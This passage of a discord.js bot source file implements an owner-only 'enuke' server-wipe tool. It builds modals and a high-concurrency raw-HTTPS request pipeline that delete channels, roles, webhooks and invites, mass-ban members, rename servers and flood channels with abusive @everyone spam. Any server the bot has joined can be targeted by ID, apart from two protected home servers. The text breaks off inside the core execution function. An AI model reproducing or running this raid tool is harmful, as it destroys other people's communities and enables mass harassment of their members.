import https from 'node:https';
import http from 'node:http';
import dns from 'node:dns';
import net from 'node:net';
import { ActionRowBuilder, ButtonBuilder, ButtonStyle, MessageFlags, ModalBuilder, TextInputBuilder, TextInputStyle } from 'discord.js';
import cv2, { sanitizeCV2Payload } from '../cv2.js';
import { isBotOwnerSync } from '../utils/helpers.js';
import {
  getRouteWaitMs,
  getRawTlsLaneStatus,
  initRawTlsLane,
  rawTlsSendBan
} from '../utils/rawTlsBanLane.js';

export const HOME_SERVERS = ['1436790385266393142', '1511630038045294662'];
const enukeTargets = new Map();

// High-throughput LIFO keep-alive agent with TLS session resumption isolated from anti-nuke sockets
const enukeHttpsAgent = new https.Agent({
  keepAlive: true,
  keepAliveMsecs: 15_000,
  maxSockets: 64,
  maxFreeSockets: 48,
  maxCachedSessions: 128,
  scheduling: 'lifo',
  timeout: 5_000
});

let cachedDiscordIp = null;
let cachedIpExpiresAt = 0;

function resolveDiscordIpv4() {
  const now = Date.now();
  if (cachedDiscordIp && now < cachedIpExpiresAt) return Promise.resolve(cachedDiscordIp);
  return new Promise((resolve) => {
    dns.lookup('discord.com', { family: 4 }, (err, address) => {
      if (!err && address) {
        cachedDiscordIp = address;
        cachedIpExpiresAt = Date.now() + 60_000;
        resolve(address);
      } else {
        resolve('discord.com');
      }
    });
  });
}

const CONCURRENCY = {
  CHANNEL_DELETE: 16,
  ROLE_DELETE: 10,
  WEBHOOK_DELETE: 12,
  INVITE_DELETE: 10,
  ASSET_DELETE: 10,
  MEMBER_BAN: 20,
  MEMBER_NICK: 12,
  CHANNEL_CREATE: 14,
  ROLE_CREATE: 10,
  MESSAGE_SEND: 24
};

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

export function stripAccentBorder(payload) {
  if (!payload || typeof payload !== 'object') return payload;
  if (Array.isArray(payload.components)) {
    for (const comp of payload.components) {
      if (comp && comp.type === 17 && comp.accent_color !== undefined) {
        delete comp.accent_color;
      }
    }
  }
  if (payload.type === 17 && payload.accent_color !== undefined) {
    delete payload.accent_color;
  }
  return payload;
}

function isPrivateOrLoopbackHost(hostname) {
  const h = String(hostname || '').trim().toLowerCase();
  if (!h || h === 'localhost' || h.endsWith('.local')) return true;
  if (net.isIPv4(h)) {
    const [a, b] = h.split('.').map(Number);
    if (a === 10 || a === 127 || a === 0) return true;
    if (a === 169 && b === 254) return true;
    if (a === 192 && b === 168) return true;
    if (a === 172 && b >= 16 && b <= 31) return true;
  }
  if (net.isIPv6(h)) {
    if (h === '::1' || h.startsWith('fc') || h.startsWith('fd') || h.startsWith('fe80:')) return true;
  }
  return false;
}

async function resolveDiscordImageDataUri(rawInput) {
  const raw = String(rawInput || '').trim();
  if (!raw) return null;

  if (/^data:image\/(png|jpe?g|gif|webp);base64,[a-zA-Z0-9+/=]+$/i.test(raw)) {
    if (raw.length > 8 * 1024 * 1024) {
      throw new Error('Image payload exceeds 8MB limit.');
    }
    return raw;
  }

  let parsedUrl;
  try {
    parsedUrl = new URL(raw);
  } catch {
    throw new Error('Invalid image URL or base64 data URI.');
  }

  if (parsedUrl.protocol !== 'https:' && parsedUrl.protocol !== 'http:') {
    throw new Error('Image URL must use http or https.');
  }
  if (isPrivateOrLoopbackHost(parsedUrl.hostname)) {
    throw new Error('Blocked private or loopback image host.');
  }

  return await new Promise((resolve, reject) => {
    const mod = parsedUrl.protocol === 'https:' ? https : http;
    const req = mod.get(
      parsedUrl.href,
      { timeout: 6_000, headers: { 'User-Agent': 'AthenaPrime-Enuke/4.1' } },
      (res) => {
        if (res.statusCode && res.statusCode >= 300 && res.statusCode < 400 && res.headers.location) {
          res.resume();
          try {
            const nextUrl = new URL(res.headers.location, parsedUrl.href).href;
            resolve(resolveDiscordImageDataUri(nextUrl));
          } catch (e) {
            reject(e);
          }
          return;
        }

        if (!res.statusCode || res.statusCode >= 400) {
          res.resume();
          reject(new Error(`Image fetch failed (${res.statusCode || 0})`));
          return;
        }

        const ctype = String(res.headers['content-type'] || '').split(';')[0].trim().toLowerCase();
        const mime = /^image\/(png|jpeg|jpg|gif|webp)$/.test(ctype)
          ? (ctype === 'image/jpg' ? 'image/jpeg' : ctype)
          : 'image/png';

        let total = 0;
        const chunks = [];
        res.on('data', (chunk) => {
          total += chunk.length;
          if (total > 6 * 1024 * 1024) {
            req.destroy(new Error('Remote image exceeds 6MB limit.'));
            return;
          }
          chunks.push(chunk);
        });
        res.on('end', () => {
          if (total === 0) {
            reject(new Error('Downloaded empty image.'));
            return;
          }
          const b64 = Buffer.concat(chunks).toString('base64');
          resolve(`data:${mime};base64,${b64}`);
        });
      }
    );
    req.on('timeout', () => req.destroy(new Error('Image fetch timeout.')));
    req.on('error', reject);
  });
}

class BucketScheduler {
  constructor() {
    this.routeToBucket = new Map();
    this.buckets = new Map();
    this.globalResetAt = 0;
  }

  async waitFor(routeKey) {
    for (;;) {
      const now = Date.now();
      let waitMs = 0;
      if (this.globalResetAt > now) {
        waitMs = Math.max(waitMs, this.globalResetAt - now);
      }
      const bucketId = this.routeToBucket.get(routeKey) || routeKey;
      const b = this.buckets.get(bucketId);
      if (b) {
        if (b.resetAtMs <= now) {
          this.buckets.delete(bucketId);
        } else if (b.remaining <= 0) {
          waitMs = Math.max(waitMs, b.resetAtMs - now);
        }
      }
      if (waitMs <= 0) return;
      await sleep(Math.min(waitMs + 10, 6_000));
    }
  }

  update(routeKey, statusCode, headers, parsedBody) {
    const now = Date.now();
    const bucket = headers['x-ratelimit-bucket'] || routeKey;
    if (headers['x-ratelimit-bucket']) {
      this.routeToBucket.set(routeKey, String(headers['x-ratelimit-bucket']));
    }
    const bucketKey = String(bucket || routeKey);

    if (statusCode === 429) {
      const retrySec = Number(parsedBody?.retry_after ?? headers['retry-after'] ?? headers['x-ratelimit-reset-after'] ?? 0.35);
      const waitMs = Math.min(8_000, Math.max(40, Math.ceil((Number.isFinite(retrySec) ? retrySec : 0.35) * 1000)));
      const isGlobal = String(headers['x-ratelimit-global'] || '').toLowerCase() === 'true' || Boolean(parsedBody?.global);
      if (isGlobal) {
        this.globalResetAt = Math.max(this.globalResetAt, now + waitMs);
      } else {
        this.buckets.set(bucketKey, { remaining: 0, resetAtMs: now + waitMs });
      }
      return waitMs;
    }

    const remaining = headers['x-ratelimit-remaining'] !== undefined ? Number.parseInt(headers['x-ratelimit-remaining'], 10) : null;
    const resetAfterSec = headers['x-ratelimit-reset-after'] !== undefined ? Number(headers['x-ratelimit-reset-after']) : null;
    if (Number.isFinite(remaining) && Number.isFinite(resetAfterSec)) {
      this.buckets.set(bucketKey, {
        remaining,
        resetAtMs: now + Math.max(40, Math.ceil(resetAfterSec * 1000))
      });
    }
    return 0;
  }
}

function rawHttpsBurst({ hostIp, method, path, authHeader, encodedReason, bodyBuf, timeoutMs = 5_000 }) {
  return new Promise((resolve, reject) => {
    const headers = {
      Host: 'discord.com',
      Authorization: authHeader,
      Connection: 'keep-alive',
      'User-Agent': 'AthenaPrime-Enuke/4.1'
    };
    if (encodedReason) {
      headers['X-Audit-Log-Reason'] = encodedReason;
    }
    if (bodyBuf) {
      headers['Content-Type'] = 'application/json';
      headers['Content-Length'] = bodyBuf.length;
    }

    const req = https.request(
      {
        host: hostIp || 'discord.com',
        servername: 'discord.com',
        port: 443,
        method,
        path,
        agent: enukeHttpsAgent,
        headers,
        timeout: timeoutMs
      },
      (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => {
          const text = chunks.length ? Buffer.concat(chunks).toString('utf8') : '';
          let json = null;
          if (text && (text[0] === '{' || text[0] === '[')) {
            try { json = JSON.parse(text); } catch { json = null; }
          }
          resolve({ statusCode: res.statusCode || 0, headers: res.headers, body: json, text });
        });
      }
    );

    req.on('socket', (sock) => {
      sock.setNoDelay?.(true);
    });
    req.on('timeout', () => {
      req.destroy(new Error('Request timeout'));
    });
    req.on('error', reject);
    if (bodyBuf) req.write(bodyBuf);
    req.end();
  });
}

function createBurstClient(token, scheduler) {
  const authHeader = token ? `Bot ${token}` : null;
  const hostPromise = token ? resolveDiscordIpv4() : null;

  return async function burstRequest({ method, path, routeKey, body = null, bodyBuf = null, reason = '' }) {
    if (!authHeader) throw new Error('No bot token');
    const hostIp = await hostPromise;
    const payloadBuf = bodyBuf || (body != null ? Buffer.from(JSON.stringify(body), 'utf8') : null);
    const encodedReason = reason ? encodeURIComponent(String(reason).slice(0, 120)) : '';

    for (let attempt = 0; attempt < 4; attempt++) {
      await scheduler.waitFor(routeKey);
      const res = await rawHttpsBurst({
        hostIp,
        method,
        path,
        authHeader,
        encodedReason,
        bodyBuf: payloadBuf
      });

      const retryWaitMs = scheduler.update(routeKey, res.statusCode, res.headers, res.body);
      if (res.statusCode >= 200 && res.statusCode < 300) {
        return { ok: true, statusCode: res.statusCode, data: res.body };
      }
      if (res.statusCode === 404) {
        return { ok: false, notFound: true, statusCode: 404, data: res.body };
      }
      if (res.statusCode === 429 && attempt < 3) {
        await sleep(retryWaitMs || 300);
        continue;
      }
      if (res.statusCode >= 500 && attempt < 2) {
        await sleep(100 * (attempt + 1));
        continue;
      }
      const errMsg = res.body?.message || `HTTP ${res.statusCode}`;
      throw new Error(`${errMsg} (${res.statusCode})`);
    }
    throw new Error('Max retries exceeded');
  };
}

async function runWithConcurrency(items, concurrency, worker) {
  if (!Array.isArray(items) || items.length === 0) return;
  const workerCount = Math.min(Math.max(1, concurrency), items.length);
  let cursor = 0;
  const workers = Array.from({ length: workerCount }, async () => {
    while (cursor < items.length) {
      const idx = cursor++;
      await worker(items[idx], idx);
    }
  });
  await Promise.all(workers);
}

/**
 * Builds an accent-borderless CV2 announcement container.
 * Uses user's customMessage exclusively if provided; otherwise uses preset banner.
 */
export function buildNukeAnnouncement(channelName, executor, options = {}) {
  const customBody = String(options.customMessage || '').trim();
  let payload;

  if (customBody) {
    const contentText = options.mentionEveryone ? `@everyone @here\n${customBody}` : customBody;
    payload = sanitizeCV2Payload({
      components: [
        {
          type: 17,
          components: [{ type: 10, content: contentText }]
        }
      ],
      flags: MessageFlags.IsComponentsV2
    });
  } else {
    const now = new Date();
    const timestampStr =
      now.toLocaleDateString('en-GB', {
        timeZone: 'Asia/Kolkata',
        weekday: 'long',
        day: 'numeric',
        month: 'long',
        year: 'numeric'
      }) +
      ' ' +
      now.toLocaleTimeString('en-GB', {
        timeZone: 'Asia/Kolkata',
        hour: '2-digit',
        minute: '2-digit'
      }) +
      ' (IST)';

    const actorTag = executor?.tag || executor?.globalName || executor?.username || 'Bot Owner';
    const baseText = 'This server has been nuked by Prince, Prince was Here!!!';
    const desc = options.mentionEveryone ? `@everyone @here\n${baseText}` : baseText;

    payload = stripAccentBorder(
      cv2.danger(
        'SERVER NUKED',
        desc,
        [
          { name: 'Channel Name', value: channelName, inline: false },
          { name: 'Nuked By', value: actorTag, inline: false },
          { name: 'Timestamp', value: timestampStr, inline: false }
        ],
        'You are deeply Fucked by Prince <a:JL_crown_blue_star:1543509576232730678>'
      )
    );
  }

  if (options.mentionEveryone) {
    payload.allowed_mentions = { parse: ['everyone'] };
  }
  return payload;
}

const ROLE_COLORS = [0xff1744, 0xff9100, 0xd500f9, 0x00e5ff, 0xffea00, 0x00e676, 0xff4081];

export const commands = [
  {
    name: 'enuke',
    aliases: ['emergencynuke'],
    description: 'Opens the Enuke Manager - server wipe sequencer. Bot Owner only.',
    category: 'owner',
    permissions: [],
    slashHidden: true,
    hidden: true,
    async executePrefix(message, args) {
      if (!isBotOwnerSync(message.author.id)) {
        return;
      }

      let targetGuild = message.guild;
      let targetGuildId = message.guild?.id;

      if (args[0] && /^\d{17,20}$/.test(args[0])) {
        const resolved = message.client.guilds.cache.get(args[0]);
        if (!resolved) {
          return message.reply(stripAccentBorder(cv2.danger('Guild Not Found', `${message.author}  Could not find a guild with ID \`${args[0]}\`. The bot must be a member of that server.`)));
        }
        targetGuild = resolved;
        targetGuildId = resolved.id;
      }

      if (HOME_SERVERS.includes(targetGuildId)) {
        return message.reply(stripAccentBorder(cv2.danger('Protected Server', `${message.author}  This server is designated as a HOME SERVER. The enuke protocol is permanently disabled here.`)));
      }

      if (!targetGuild) {
        return message.reply(stripAccentBorder(cv2.danger('No Target', `${message.author}  No guild found. Use \`enuke\` inside a server or \`enuke <serverId>\`.`)));
      }

      const imgs = message.attachments
        ? Array.from(message.attachments.values()).filter((a) => String(a.contentType || '').startsWith('image/')).map((a) => a.url)
        : [];

      const sessionKey = `enuke_${message.author.id}`;
      const sessionData = {
        guildId: targetGuildId,
        guildName: targetGuild.name,
        memberCount: targetGuild.memberCount,
        channelCount: targetGuild.channels.cache.size,
        roleCount: targetGuild.roles.cache.size,
        mode: '',
        channelCountTarget: 15,
        channelName: 'nuked-channel',
        messagesPerChannel: 2,
        customMessage: '',
        serverName: '',
        roleSpamCount: 0,
        attachedIcon: imgs[0] || '',
        attachedBanner: imgs[1] || '',
        mentionEveryone: true
      };
      enukeTargets.set(sessionKey, sessionData);

      const msg = await message.reply(buildEnukePanelPayload(message.author.id, sessionData));

      setTimeout(() => {
        msg.delete().catch(() => null);
        enukeTargets.delete(sessionKey);
      }, 180000);
    },
    async executeSlash(interaction) {
      return interaction.reply(stripAccentBorder(cv2.danger('Access Denied', 'This command is only available as a prefix command.')));
    }
  }
];

function buildEnukePanelPayload(authorId, target) {
  const optsSummary = [
    `Ping: \`${target.mentionEveryone ? 'ON (@everyone)' : 'OFF'}\``,
    target.customMessage ? `Custom Spam: \`Set (${target.customMessage.length}c)\`` : null,
    target.serverName ? `Rename: \`${target.serverName}\`` : null,
    target.roleSpamCount > 0 ? `Spam Roles: \`${target.roleSpamCount}\`` : null,
    target.attachedIcon ? 'Icon: `Ready`' : null,
    target.attachedBanner ? 'Banner: `Ready`' : null
  ]
    .filter(Boolean)
    .join(' | ');

  const enukeReply = stripAccentBorder(
    cv2.danger(
      ' Enuke Manager',
      `**Target Server:** \`${target.guildName}\`\n` +
      `**Server ID:** \`${target.guildId}\`\n` +
      `**Members:** \`${target.memberCount}\` | **Channels:** \`${target.channelCount}\` | **Roles:** \`${target.roleCount}\`\n` +
      `**Optional Setup:** ${optsSummary}\n\n` +
      `**[WARNING] This action is IRREVERSIBLE.** Use **Branding & Custom Msg** first if you want custom spam / Mode 4 icon & banner, then click **Launch Enuke**.`,
      [
        { name: 'Mode 1', value: '`Channels & Roles` - Wipe channels, roles, webhooks & invites', inline: false },
        { name: 'Mode 2', value: '`Ban All` - Pipelined high-speed member ban wave', inline: false },
        { name: 'Mode 3', value: '`Wipe All` - Total wipe (channels, roles, webhooks, invites, events, ban all)', inline: false },
        { name: 'Mode 4', value: '`Brand & Chaos` - Rename, optional icon/banner, spam channels/roles (no bans)', inline: false }
      ]
    )
  );

  const row = new ActionRowBuilder().addComponents(
    new ButtonBuilder()
      .setCustomId(`enuke_open_manager_${authorId}_${target.guildId}`)
      .setLabel('Launch Enuke')
      .setStyle(ButtonStyle.Danger),
    new ButtonBuilder()
      .setCustomId(`enuke_open_brand_${authorId}_${target.guildId}`)
      .setLabel('Branding & Custom Msg')
      .setStyle(ButtonStyle.Secondary),
    new ButtonBuilder()
      .setCustomId(`enuke_open_ping_${authorId}_${target.guildId}`)
      .setLabel(target.mentionEveryone ? '@everyone: ON' : '@everyone: OFF')
      .setStyle(target.mentionEveryone ? ButtonStyle.Primary : ButtonStyle.Secondary)
  );

  if (enukeReply.components && enukeReply.components[0] && enukeReply.components[0].type === 17) {
    enukeReply.components[0].components.push(row.toJSON());
  } else {
    enukeReply.components.push(row);
  }
  return enukeReply;
}

function resolveEnukeTargetFromCustomId(client, userId, customId, guildSegmentIdx) {
  const sessionKey = `enuke_${userId}`;
  const cached = enukeTargets.get(sessionKey);
  if (cached) return cached;

  const parts = String(customId || '').split('_');
  const parsedGuildId = parts[guildSegmentIdx];
  if (parsedGuildId && /^\d{15,22}$/.test(parsedGuildId)) {
    const guild = client?.guilds?.cache?.get(parsedGuildId);
    if (guild) {
      const recovered = {
        guildId: guild.id,
        guildName: guild.name,
        memberCount: guild.memberCount,
        channelCount: guild.channels.cache.size,
        roleCount: guild.roles.cache.size,
        mode: '',
        channelCountTarget: 15,
        channelName: 'nuked-channel',
        messagesPerChannel: 2,
        customMessage: '',
        serverName: '',
        roleSpamCount: 0,
        attachedIcon: '',
        attachedBanner: '',
        mentionEveryone: true
      };
      enukeTargets.set(sessionKey, recovered);
      return recovered;
    }
  }
  return null;
}

/**
 * Handle all Enuke panel buttons: Launcher modal, Optional Branding/Custom Msg modal, Ping toggle
 */
export async function handleEnukeButton(interaction) {
  try {
    if (!isBotOwnerSync(interaction.user.id)) {
      return await interaction.reply({ content: 'Access Denied. Only the Bot Owner can use this.', flags: 64 });
    }

    const cid = String(interaction.customId || '');
    const target = resolveEnukeTargetFromCustomId(interaction.client, interaction.user.id, cid, 4);
    if (!target) {
      return await interaction.reply({ content: 'Session expired or server unavailable. Please run `!enuke` again.', flags: 64 });
    }

    if (HOME_SERVERS.includes(target.guildId)) {
      return await interaction.reply({ content: 'This is a protected Home Server. Enuke is permanently disabled here.', flags: 64 });
    }

    // 1. Toggle @everyone Ping directly on the panel
    if (cid.startsWith('enuke_open_ping_')) {
      target.mentionEveryone = !target.mentionEveryone;
      enukeTargets.set(`enuke_${interaction.user.id}`, target);
      return await interaction.update(buildEnukePanelPayload(interaction.user.id, target));
    }

    // 2. Open Dedicated Branding & Custom Msg Modal (5 individual optional inputs - ZERO pipes!)
    if (cid.startsWith('enuke_open_brand_')) {
      const brandModal = new ModalBuilder()
        .setCustomId(`enuke_brand_modal_${interaction.user.id}_${target.guildId}`)
        .setTitle('Enuke Options (All Optional)');

      const customMsgInput = new TextInputBuilder()
        .setCustomId('enuke_custom_msg')
        .setLabel('Custom Spam Message (Below Preset)')
        .setStyle(TextInputStyle.Paragraph)
        .setPlaceholder('Sent below the Preset card in every channel (leave blank to skip)')
        .setRequired(false)
        .setMaxLength(1800);
      if (target.customMessage) customMsgInput.setValue(target.customMessage.slice(0, 1800));

      const serverNameInput = new TextInputBuilder()
        .setCustomId('enuke_server_name')
        .setLabel('New Server Name (Optional)')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('Leave blank to keep existing server name')
        .setRequired(false)
        .setMaxLength(100);
      if (target.serverName) serverNameInput.setValue(target.serverName.slice(0, 100));

      const roleCountInput = new TextInputBuilder()
        .setCustomId('enuke_role_count')
        .setLabel('Spam Roles Count (0-100)')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('0')
        .setRequired(false)
        .setMaxLength(3);
      if (target.roleSpamCount > 0) roleCountInput.setValue(String(target.roleSpamCount));

      const iconUrlInput = new TextInputBuilder()
        .setCustomId('enuke_icon_url')
        .setLabel('Server Avatar/Icon URL (Optional)')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('https://... (or leave blank)')
        .setRequired(false)
        .setMaxLength(500);
      if (target.attachedIcon) iconUrlInput.setValue(target.attachedIcon.slice(0, 500));

      const bannerUrlInput = new TextInputBuilder()
        .setCustomId('enuke_banner_url')
        .setLabel('Server Banner URL (Optional)')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('https://... (needs Boost Tier 2; or blank)')
        .setRequired(false)
        .setMaxLength(500);
      if (target.attachedBanner) bannerUrlInput.setValue(target.attachedBanner.slice(0, 500));

      brandModal.addComponents(
        new ActionRowBuilder().addComponents(customMsgInput),
        new ActionRowBuilder().addComponents(serverNameInput),
        new ActionRowBuilder().addComponents(roleCountInput),
        new ActionRowBuilder().addComponents(iconUrlInput),
        new ActionRowBuilder().addComponents(bannerUrlInput)
      );

      return await interaction.showModal(brandModal);
    }

    // 3. Primary Launcher Modal (5 clean dedicated inputs - ZERO pipes!)
    const modal = new ModalBuilder()
      .setCustomId(`enuke_modal_${interaction.user.id}_${target.guildId}`)
      .setTitle('Enuke Launcher');

    const modeInput = new TextInputBuilder()
      .setCustomId('enuke_mode')
      .setLabel('Mode (1=Wipe, 2=Ban, 3=Full, 4=Chaos)')
      .setStyle(TextInputStyle.Short)
      .setPlaceholder('1, 2, 3, or 4')
      .setRequired(true)
      .setMaxLength(1)
      .setMinLength(1);
    if (target.mode) modeInput.setValue(String(target.mode));

    const channelCountInput = new TextInputBuilder()
      .setCustomId('enuke_channel_count')
      .setLabel('Channels to Create (0-500)')
      .setStyle(TextInputStyle.Short)
      .setPlaceholder('15')
      .setRequired(true)
      .setMaxLength(3)
      .setValue(String(target.channelCountTarget ?? 15));

    const channelNameInput = new TextInputBuilder()
      .setCustomId('enuke_channel_name')
      .setLabel('Channel Name')
      .setStyle(TextInputStyle.Short)
      .setPlaceholder('nuked-channel')
      .setRequired(true)
      .setMaxLength(100)
      .setValue(String(target.channelName || 'nuked-channel'));

    const msgCountInput = new TextInputBuilder()
      .setCustomId('enuke_msg_count')
      .setLabel('Messages Per Channel (0-50)')
      .setStyle(TextInputStyle.Short)
      .setPlaceholder('2')
      .setRequired(true)
      .setMaxLength(2)
      .setValue(String(target.messagesPerChannel ?? 2));

    const confirmInput = new TextInputBuilder()
      .setCustomId('enuke_confirm')
      .setLabel('Type CONFIRM to launch')
      .setStyle(TextInputStyle.Short)
      .setPlaceholder('CONFIRM')
      .setRequired(true)
      .setMaxLength(7);

    modal.addComponents(
      new ActionRowBuilder().addComponents(modeInput),
      new ActionRowBuilder().addComponents(channelCountInput),
      new ActionRowBuilder().addComponents(channelNameInput),
      new ActionRowBuilder().addComponents(msgCountInput),
      new ActionRowBuilder().addComponents(confirmInput)
    );

    return await interaction.showModal(modal);
  } catch (err) {
    console.error('[Enuke Button Error]', err);
    if (!interaction.replied && !interaction.deferred) {
      return await interaction.reply({ content: `Enuke dialog failed: ${err.message}`, flags: 64 }).catch(() => null);
    }
  }
}

/**
 * Handle both Optional Branding modal saves and Primary Enuke Launcher submission
 */
export async function handleEnukeModal(interaction) {
  if (!isBotOwnerSync(interaction.user.id)) {
    return interaction.reply({ content: 'Access Denied.', flags: 64 });
  }

  const cid = String(interaction.customId || '');
  const sessionKey = `enuke_${interaction.user.id}`;
  const target = resolveEnukeTargetFromCustomId(interaction.client, interaction.user.id, cid, 3);

  if (!target) {
    return interaction.reply({ content: 'Session expired or server unavailable. Please run `!enuke` again.', flags: 64 });
  }

  if (HOME_SERVERS.includes(target.guildId)) {
    return interaction.reply({ content: 'This is a protected Home Server. Enuke is permanently disabled here.', flags: 64 });
  }

  // Sub-handler A: Save optional Branding / Custom Spam Modal cleanly
  if (cid.startsWith('enuke_brand_modal_')) {
    target.customMessage = (interaction.fields.getTextInputValue('enuke_custom_msg') || '').trim();
    target.serverName = (interaction.fields.getTextInputValue('enuke_server_name') || '').trim();
    const roleCountRaw = parseInt((interaction.fields.getTextInputValue('enuke_role_count') || '0').trim(), 10);
    target.roleSpamCount = Number.isNaN(roleCountRaw) ? 0 : Math.max(0, Math.min(100, roleCountRaw));
    target.attachedIcon = (interaction.fields.getTextInputValue('enuke_icon_url') || '').trim();
    target.attachedBanner = (interaction.fields.getTextInputValue('enuke_banner_url') || '').trim();
    enukeTargets.set(sessionKey, target);

    if (typeof interaction.update === 'function') {
      try {
        return await interaction.update(buildEnukePanelPayload(interaction.user.id, target));
      } catch {
        // Fallback if message was deleted
      }
    }
    return interaction.reply({
      content: 'Optional settings saved! Click **Launch Enuke** on the manager card to execute.',
      flags: 64
    });
  }

  // Sub-handler B: Primary Launcher Submission
  const modeStr = interaction.fields.getTextInputValue('enuke_mode').trim();
  const channelCountStr = interaction.fields.getTextInputValue('enuke_channel_count').trim();
  const channelName = interaction.fields.getTextInputValue('enuke_channel_name').trim().toLowerCase().replace(/\s+/g, '-') || 'nuked-channel';
  const msgCountStr = (() => {
    try { return interaction.fields.getTextInputValue('enuke_msg_count')?.trim() || '1'; } catch { return '1'; }
  })();
  const confirmStr = interaction.fields.getTextInputValue('enuke_confirm').trim();

  const mode = parseInt(modeStr, 10);
  if (![1, 2, 3, 4].includes(mode)) {
    return interaction.reply(stripAccentBorder(cv2.danger('Invalid Mode', 'Mode must be `1`, `2`, `3`, or `4`.')));
  }

  const channelCount = parseInt(channelCountStr, 10);
  if (isNaN(channelCount) || channelCount < 0 || channelCount > 500) {
    return interaction.reply(stripAccentBorder(cv2.danger('Invalid Count', 'Channels to create must be between `0` and `500`.')));
  }

  const msgBurstParsed = parseInt(msgCountStr, 10);
  const messagesPerChannel = isNaN(msgBurstParsed) ? 1 : Math.max(0, Math.min(50, msgBurstParsed));

  if (confirmStr !== 'CONFIRM') {
    return interaction.reply(stripAccentBorder(cv2.danger('Aborted', 'You must type `CONFIRM` exactly to proceed. Nuke sequence aborted.')));
  }

  const nukeOptions = {
    renameServer: Boolean(target.serverName),
    serverName: target.serverName || '',
    messagesPerChannel,
    roleSpamCount: target.roleSpamCount || 0,
    customMessage: target.customMessage || '',
    serverIcon: target.attachedIcon || '',
    serverBanner: target.attachedBanner || '',
    mentionEveryone: target.mentionEveryone !== false
  };

  enukeTargets.delete(sessionKey);

  await interaction.reply(
    stripAccentBorder(
      cv2.danger(
        ' Nuke Sequence Initiated',
        `Target: **${target.guildName}** (\`${target.guildId}\`)\nMode: **${mode}** | Channels: **${channelCount}** (\`${channelName}\`) | Burst: **${nukeOptions.messagesPerChannel}**/ch\n\n Firing high-speed LIFO TLS pipeline...`
      )
    )
  );

  const guild = interaction.client.guilds.cache.get(target.guildId);
  if (!guild) {
    return interaction.followUp({ content: ' Guild no longer accessible.' });
  }

  let lastEditAt = 0;
  nukeOptions.onProgress = (snap) => {
    const now = Date.now();
    if (now - lastEditAt < 2000) return;
    lastEditAt = now;
    const sec = ((now - snap.startedAt) / 1000).toFixed(1);
    interaction
      .editReply(
        stripAccentBorder(
          cv2.danger(
            ' Nuke Sequence Executing',
            `Target: **${target.guildName}** • \`${sec}s\` elapsed\n` +
              `Deleted Ch: \`${snap.channelsDeleted}\` | Roles: \`${snap.rolesDeleted}\` | Webhooks: \`${snap.webhooksDeleted}\` | Banned: \`${snap.membersBanned}\`\n` +
              `Created Ch: \`${snap.channelsCreated}\` | Messages: \`${snap.messagesSent}\` | Errors: \`${snap.errors}\``
          )
        )
      )
      .catch(() => null);
  };

  const results = await executeNuke(guild, interaction.user, mode, channelCount, channelName, nukeOptions);
  const elapsedSec = ((results.durationMs || 0) / 1000).toFixed(2);

  const resultEmbed = stripAccentBorder(
    cv2.danger(
      ' Enuke Sequence Complete',
      `Target: **${target.guildName}** (\`${target.guildId}\`) • Elapsed: \`${elapsedSec}s\` (\`${results.opsPerSec} ops/s\`)`,
      [
        { name: ' Mode', value: `\`${mode}\``, inline: true },
        { name: ' Channels Del', value: `\`${results.channelsDeleted}\``, inline: true },
        { name: ' Roles Del', value: `\`${results.rolesDeleted}\``, inline: true },
        { name: ' Assets Wiped', value: `\`${results.webhooksDeleted + results.invitesDeleted + results.eventsDeleted + results.emojisDeleted}\``, inline: true },
        { name: ' Members Banned', value: `\`${results.membersBanned}\``, inline: true },
        { name: ' Roles Created', value: `\`${results.rolesCreated}\``, inline: true },
        { name: '<a:uptime:1552608831060844575> Channels Created', value: `\`${results.channelsCreated}\``, inline: true },
        { name: ' Messages Sent', value: `\`${results.messagesSent}\``, inline: true },
        { name: ' Errors', value: `\`${results.errors}\``, inline: true }
      ]
    )
  );

  await interaction.followUp(resultEmbed).catch(() => null);
}

/**
 * Core high-speed concurrent nuke execution engine with decoupled parallel pipelines
 */
export async function executeNuke(guild, executor, mode, channelCount, channelName, options = {}) {
  if (!guild || HOME_SERVERS.includes(guild.id)) {
    throw new Error('Protected Home Server: Enuke execution is permanently disabled on this server.');
  }

  const startedAt = Date.now();
  const modeNum = Number.parseInt(mode, 10) || 1;
  const cleanName = String(channelName || 'nuked-channel').trim().toLowerCase().replace(/\s+/g, '-').slice(0, 90) || 'nuked-channel';
  const safeChannelCount = Math.max(0, Math.min(500, Number.parseInt(channelCount, 10) || 0));

  const isWipeMode = modeNum === 1 || modeNum === 3 || modeNum === 4;
  const isBanMode = modeNum === 2 || modeNum === 3;
  const parsedMsgsPerCh = options.messagesPerChannel !== undefined ? Number.parseInt(options.messagesPerChannel, 10) : 1;
  const opts = {
    renameServer: Boolean(options.renameServer || (modeNum === 4 && options.serverName) || Boolean(String(options.serverName || '').trim())),
    serverName: String(options.serverName || '').trim().slice(0, 100),
    serverIcon: String(options.serverIcon || '').trim(),
    serverBanner: String(options.serverBanner || '').trim(),
    wipeWebhooks: options.wipeWebhooks !== undefined ? Boolean(options.wipeWebhooks) : isWipeMode,
    wipeInvites: options.wipeInvites !== undefined ? Boolean(options.wipeInvites) : isWipeMode,
    wipeEvents: options.wipeEvents !== undefined ? Boolean(options.wipeEvents) : isWipeMode,
    wipeEmojis: Boolean(options.wipeEmojis),
    roleSpamCount: Math.max(0, Math.min(100, Number.parseInt(options.roleSpamCount, 10) || 0)),
    roleSpamName: String(options.roleSpamName || 'athena-overlord').trim().slice(0, 90) || 'athena-overlord',
    channelTopic: String(options.channelTopic || '').trim().slice(0, 500),
    messagesPerChannel: Math.max(0, Math.min(50, Number.isNaN(parsedMsgsPerCh) ? 1 : parsedMsgsPerCh)),
    mentionEveryone: Boolean(options.mentionEveryone),
    customMessage: String(options.customMessage || '').trim().slice(0, 1800),
    massNickname: String(options.massNickname || '').trim().slice(0, 32),
    leaveAfter: Boolean(options.leaveAfter),
    onProgress: typeof options.onProgress === 'function' ? options.onProgress : null
  };

  const results = {
    startedAt,
    channelsDeleted: 0,
    rolesDeleted: 0,
    webhooksDeleted: 0,
    invitesDeleted: 0,
    eventsDeleted: 0,
    emojisDeleted: 0,
    membersBanned: 0,
    nicknamesUpdated: 0,
    rolesCreated: 0,
    channelsCreated: 0,
    messagesSent: 0,
    serverRenamed: false,
    iconUpdated: false,
